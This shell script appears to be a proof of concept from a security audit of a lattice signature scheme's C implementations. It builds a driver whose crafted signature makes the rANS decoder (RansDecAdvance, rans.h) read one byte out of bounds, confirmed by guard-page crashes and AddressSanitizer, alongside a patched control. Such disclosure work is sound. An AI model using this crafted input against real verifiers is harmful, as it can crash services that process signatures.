#!/bin/sh
# sign-07-14: RansDecAdvance (rans.h:145-149) checks *pptr < end only before
# entering `do x = (x << 8) | *ptr++; while (x < RANS_BYTE_L);`. Even with a
# valid in-bounds z2 byte count cnt = POLYZ2_PACKEDBYTES - 2 (153/163/938),
# initial state 0x20000000 followed by zeros reads 1 byte past sig + SIGNATUREBYTES.
# Verifies across all 6 Reference and Optimized trees:
#   - GCC -O2 guard page: honest @ slack=0 accepted; crafted @ slack=0 SIGSEGV;
#     crafted @ slack=1 rejects cleanly for all 256 tail-byte values (0/256 accepted).
#   - /usr/bin/clang -O2 guard page (when present): honest accepted; crafted SIGSEGV.
#   - Patched-loop control (`while (x < RANS_BYTE_L && ptr < end)`): rejects @ slack=0.
#   - GCC ASan (-O1 -g -fsanitize=address): honest clean; crafted hits
#     heap-buffer-overflow READ of size 1 at rans.h:147.
set -u

ROOT="$(cd "$(dirname "$0")/.." && pwd)" || exit 2
TMPDIR="${TMPDIR:-/tmp}"
WORK=$(mktemp -d "${TMPDIR%/}/sign07_14.XXXXXX") || exit 2
trap 'rm -rf "$WORK"' EXIT HUP INT TERM
ulimit -c 0 2>/dev/null

command -v gcc >/dev/null 2>&1 || { echo 'SKIP sign-07-14: gcc unavailable'; exit 77; }
bad() { echo "NOT CONFIRMED sign-07-14: $1"; exit 1; }

IMPL="$ROOT/sign-07/Implementations"
for t in Reference Optimized; do
    for L in 128 256 512; do
        d="$IMPL/${t}_Implementation/CS-$L"
        [ -f "$d/rans.h" ] && [ -f "$d/encodings.c" ] || bad "missing $d"
        grep -Fq 'if (x < RANS_BYTE_L && *pptr < end)' "$d/rans.h" &&
            grep -Fq 'do x = (x << 8) | *ptr++; while (x < RANS_BYTE_L);' "$d/rans.h" &&
            grep -Fq 'const uint8_t* buf_end = buf + len;' "$d/encodings.c" ||
            bad "$d differs from shipped source"
    done
done
echo 'source: RansDecAdvance checks *pptr < end only on entry before the do..while loop in all 6 trees'

mkdir -p "$WORK/inc"
cat <<'EOF' > "$WORK/inc/NTT.h"
#ifndef NGCC_NTT_FORWARD_H
#define NGCC_NTT_FORWARD_H
#define MultiplyNTT MultiplyNTT_unused_decl
#include "ntt.h"
#undef MultiplyNTT
#endif
EOF

cat <<'EOF' > "$WORK/driver.c"
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <unistd.h>
#include "params.h"
#include "cs.h"
#include "drng.h"

DRNG_ctx drng_algorithm;
static uint8_t pk[PUBLICKEYBYTES], sk[SECRETKEYBYTES], sig[SIGNATUREBYTES];
static const uint8_t msg[32] = "sign-07-14 RansDecAdvance oob!!";

static size_t z2_offset(void)
{
    return POLYC_PACKEDBYTES + POLYZ0L_PACKEDBYTES + POLYZ0H_PACKEDBYTES
         + l * POLYZ1L_PACKEDBYTES + POLYZ1H_PACKEDBYTES;
}

static int run_guarded(const uint8_t *s, size_t slack, uint8_t tail_byte)
{
    size_t pg = (size_t)sysconf(_SC_PAGESIZE);
    size_t len = SIGNATUREBYTES + slack;
    size_t np = (len + pg - 1) / pg;
    uint8_t *m = mmap(NULL, (np + 1) * pg, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED || mprotect(m + np * pg, pg, PROT_NONE) != 0)
        return -1;
    uint8_t *p = m + np * pg - len;
    memcpy(p, s, SIGNATUREBYTES);
    if (slack > 0)
        memset(p + SIGNATUREBYTES, tail_byte, slack);
    fflush(stdout);
    pid_t pid = fork();
    if (pid == 0)
        _exit(CS_Verify(pk, msg, (int)sizeof msg, p) ? 0 : 1);
    int st = 0;
    waitpid(pid, &st, 0);
    munmap(m, (np + 1) * pg);
    return WIFSIGNALED(st) ? 128 + WTERMSIG(st) : WEXITSTATUS(st);
}

static int sweep_256_tail_bytes(const uint8_t *s)
{
    size_t pg = (size_t)sysconf(_SC_PAGESIZE);
    size_t len = SIGNATUREBYTES + 1;
    size_t np = (len + pg - 1) / pg;
    uint8_t *m = mmap(NULL, (np + 1) * pg, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED || mprotect(m + np * pg, pg, PROT_NONE) != 0)
        return -1;
    uint8_t *p = m + np * pg - len;
    memcpy(p, s, SIGNATUREBYTES);
    int accepted = 0;
    for (int b = 0; b < 256; ++b) {
        p[SIGNATUREBYTES] = (uint8_t)b;
        if (CS_Verify(pk, msg, (int)sizeof msg, p))
            accepted++;
    }
    munmap(m, (np + 1) * pg);
    return accepted;
}

int main(int argc, char **argv)
{
    uint8_t seed[48];
    memset(seed, 0x42, sizeof seed);
    init_random_number(&drng_algorithm, seed, sizeof seed);
    CS_KeyGen(pk, sk);
    if (CS_Sign(sig, sk, msg, (int)sizeof msg) != 0) {
        puts("sign failed");
        return 2;
    }

    size_t o = z2_offset();
    if (o + POLYZ2_PACKEDBYTES != SIGNATUREBYTES) {
        printf("unexpected layout: z2_off=%zu POLYZ2=%d SIG=%d\n",
               o, POLYZ2_PACKEDBYTES, SIGNATUREBYTES);
        return 2;
    }

    uint16_t cnt = (uint16_t)(POLYZ2_PACKEDBYTES - 2);
    uint8_t crafted[SIGNATUREBYTES];
    memcpy(crafted, sig, SIGNATUREBYTES);
    crafted[o] = (uint8_t)(cnt & 0xffu);
    crafted[o + 1] = (uint8_t)((cnt >> 8) & 0xffu);
    memset(crafted + o + 2, 0, cnt);
    crafted[o + 2 + 3] = 0x20u; /* little-endian initial rANS state 0x20000000 */

    const char *mode = argc > 1 ? argv[1] : "guard";
    if (strcmp(mode, "asan-honest") == 0) {
        uint8_t *h = malloc(SIGNATUREBYTES);
        memcpy(h, sig, SIGNATUREBYTES);
        bool ok = CS_Verify(pk, msg, (int)sizeof msg, h);
        free(h);
        printf("asan-honest verify=%d\n", ok ? 1 : 0);
        return ok ? 0 : 1;
    }
    if (strcmp(mode, "asan-crafted") == 0) {
        uint8_t *h = malloc(SIGNATUREBYTES);
        memcpy(h, crafted, SIGNATUREBYTES);
        bool ok = CS_Verify(pk, msg, (int)sizeof msg, h);
        free(h);
        printf("asan-crafted verify=%d\n", ok ? 1 : 0);
        return 0;
    }
    if (strcmp(mode, "patched") == 0) {
        int r_hon = run_guarded(sig, 0, 0);
        int r_cra = run_guarded(crafted, 0, 0);
        printf("patched slack0 honest=%d crafted=%d\n", r_hon, r_cra);
        return (r_hon == 0 && r_cra == 1) ? 0 : 1;
    }

    int r_hon = run_guarded(sig, 0, 0);
    int r_cra0 = run_guarded(crafted, 0, 0);
    int r_cra1 = run_guarded(crafted, 1, 0);
    int acc256 = (strcmp(mode, "guard-only") == 0) ? 0 : sweep_256_tail_bytes(crafted);
    printf("SIG=%d POLYZ2=%d cnt=%u honest_s0=%d crafted_s0=%d crafted_s1=%d tail_acc=%d/256\n",
           SIGNATUREBYTES, POLYZ2_PACKEDBYTES, (unsigned)cnt, r_hon, r_cra0, r_cra1, acc256);
    return (r_hon == 0 && r_cra0 == 139 && r_cra1 == 1 && acc256 == 0) ? 0 : 1;
}
EOF

asan=yes
echo 'int main(void){return 0;}' > "$WORK/probe.c"
gcc -fsanitize=address -o "$WORK/probe" "$WORK/probe.c" 2>/dev/null && "$WORK/probe" || asan=

has_clang=
if [ -x /usr/bin/clang ]; then
    /usr/bin/clang -O2 -o "$WORK/cprobe" "$WORK/probe.c" 2>/dev/null && "$WORK/cprobe" && has_clang=yes
fi

SRC='auxfunc.c bits-hints.c conversion.c cs.c drng.c encodings.c ntt.c sampling.c'
SRC_NO_ENC='auxfunc.c bits-hints.c conversion.c cs.c drng.c ntt.c sampling.c'
FL="-std=gnu11 -Wno-error=implicit-int -fcommon -w -I. -I$WORK/inc"

for t in Reference Optimized; do
    for L in 128 256 512; do
        d="$IMPL/${t}_Implementation/CS-$L"
        pdir="$WORK/patch_${t}_${L}"
        mkdir -p "$pdir"
        sed '/^static inline void RansDecAdvance/,/^}/s/while (x < RANS_BYTE_L);/while (x < RANS_BYTE_L \&\& ptr < end);/' "$d/rans.h" > "$pdir/rans.h"
        cp "$d/encodings.c" "$pdir/encodings.c"

        (cd "$d" && gcc -O2 $FL -o "$WORK/gcc_${t}_${L}" "$WORK/driver.c" $SRC -lm) >"$WORK/log_gcc_${t}_${L}" 2>&1 &
        (cd "$d" && gcc -O2 -std=gnu11 -Wno-error=implicit-int -fcommon -w -I"$pdir" -I. -I"$WORK/inc" \
            -o "$WORK/pat_${t}_${L}" "$WORK/driver.c" "$pdir/encodings.c" $SRC_NO_ENC -lm) >"$WORK/log_pat_${t}_${L}" 2>&1 &
        if [ -n "$asan" ]; then
            (cd "$d" && gcc -O1 -g -fsanitize=address -fno-omit-frame-pointer $FL \
                -o "$WORK/asan_${t}_${L}" "$WORK/driver.c" $SRC -lm) >"$WORK/log_asan_${t}_${L}" 2>&1 &
        fi
        if [ -n "$has_clang" ]; then
            (cd "$d" && /usr/bin/clang -O2 $FL -o "$WORK/clang_${t}_${L}" "$WORK/driver.c" $SRC -lm) >"$WORK/log_clang_${t}_${L}" 2>&1 &
        fi
    done
done
wait

for t in Reference Optimized; do
    for L in 128 256 512; do
        [ -x "$WORK/gcc_${t}_${L}" ] || { cat "$WORK/log_gcc_${t}_${L}"; bad "$t CS-$L GCC build failed"; }
        [ -x "$WORK/pat_${t}_${L}" ] || { cat "$WORK/log_pat_${t}_${L}"; bad "$t CS-$L patched build failed"; }

        out_g=$("$WORK/gcc_${t}_${L}" guard) || { echo "$out_g"; bad "$t CS-$L GCC guard run failed"; }
        out_p=$("$WORK/pat_${t}_${L}" patched) || { echo "$out_p"; bad "$t CS-$L patched control failed"; }

        clang_note="clang=skipped"
        if [ -n "$has_clang" ]; then
            [ -x "$WORK/clang_${t}_${L}" ] || { cat "$WORK/log_clang_${t}_${L}"; bad "$t CS-$L /usr/bin/clang build failed"; }
            out_c=$("$WORK/clang_${t}_${L}" guard-only) || { echo "$out_c"; bad "$t CS-$L /usr/bin/clang guard run failed"; }
            clang_note="clang_s0=139"
        fi

        asan_note="asan=skipped"
        if [ -n "$asan" ]; then
            [ -x "$WORK/asan_${t}_${L}" ] || { cat "$WORK/log_asan_${t}_${L}"; bad "$t CS-$L ASan build failed"; }
            ASAN_OPTIONS=detect_leaks=0 "$WORK/asan_${t}_${L}" asan-honest >"$WORK/ah_${t}_${L}" 2>&1 ||
                { cat "$WORK/ah_${t}_${L}"; bad "$t CS-$L ASan honest control failed"; }
            grep -q 'AddressSanitizer' "$WORK/ah_${t}_${L}" && bad "$t CS-$L ASan honest control reported error"
            ASAN_OPTIONS=detect_leaks=0 "$WORK/asan_${t}_${L}" asan-crafted >"$WORK/ac_${t}_${L}" 2>&1
            grep -q 'AddressSanitizer: heap-buffer-overflow' "$WORK/ac_${t}_${L}" &&
                grep -q 'READ of size 1' "$WORK/ac_${t}_${L}" &&
                grep -q 'rans.h:147' "$WORK/ac_${t}_${L}" &&
                grep -q '0 bytes after' "$WORK/ac_${t}_${L}" ||
                { tail -25 "$WORK/ac_${t}_${L}"; bad "$t CS-$L ASan did not report READ of size 1 at rans.h:147"; }
            asan_note="asan=heap-buffer-overflow(READ1@rans.h:147)"
        fi

        echo "$t CS-$L: $out_g | $out_p | $clang_note | $asan_note"
    done
done

echo 'ATTACK sign-07-14 CS-128/256/512 reference and optimized CONFIRMED: valid in-bounds z2 count cnt=POLYZ2_PACKEDBYTES-2 reads 1 byte past SIGNATUREBYTES in RansDecAdvance (rans.h:147), SIGSEGV at guard page, 0/256 tail bytes accepted with 1 byte slack, patched loop rejects cleanly'
exit 0
